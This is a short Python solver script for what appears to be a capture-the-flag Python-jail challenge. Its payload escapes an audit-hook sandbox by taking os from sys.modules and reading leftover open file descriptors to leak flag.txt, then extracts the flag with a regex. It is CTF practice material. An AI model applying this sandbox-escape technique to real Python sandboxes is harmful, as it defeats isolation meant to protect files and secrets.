import re
import sys

# Payload is one input() line. The jail opens flag.txt before installing its
# audit hook and keeps the fd open; os.read is not audited, so we reach `os`
# through sys.modules and read the leftover fds.
PAYLOAD = (
    "exec(\"o=sys.modules['os']\\nfor f in range(3,16):\\n"
    " try: print(f, o.read(f,300))\\n except OSError: pass\")"
)
FLAG_RE = re.compile(r"[A-Za-z0-9_]+\{[^}\n]*\}")


def main():
    # Wait for the "> " prompt, then send the payload line.
    buf = b""
    while b"> " not in buf:
        chunk = sys.stdin.buffer.read(1)
        if not chunk:
            break
        buf += chunk
    sys.stdout.write(PAYLOAD + "\n")
    sys.stdout.flush()

    out = sys.stdin.buffer.read().decode("utf-8", "replace")
    sys.stdout.write(out)
    sys.stdout.flush()
    for line in out.splitlines():
        m = FLAG_RE.search(line)
        if m:
            print(m.group(0), file=sys.stderr)


if __name__ == "__main__":
    main()
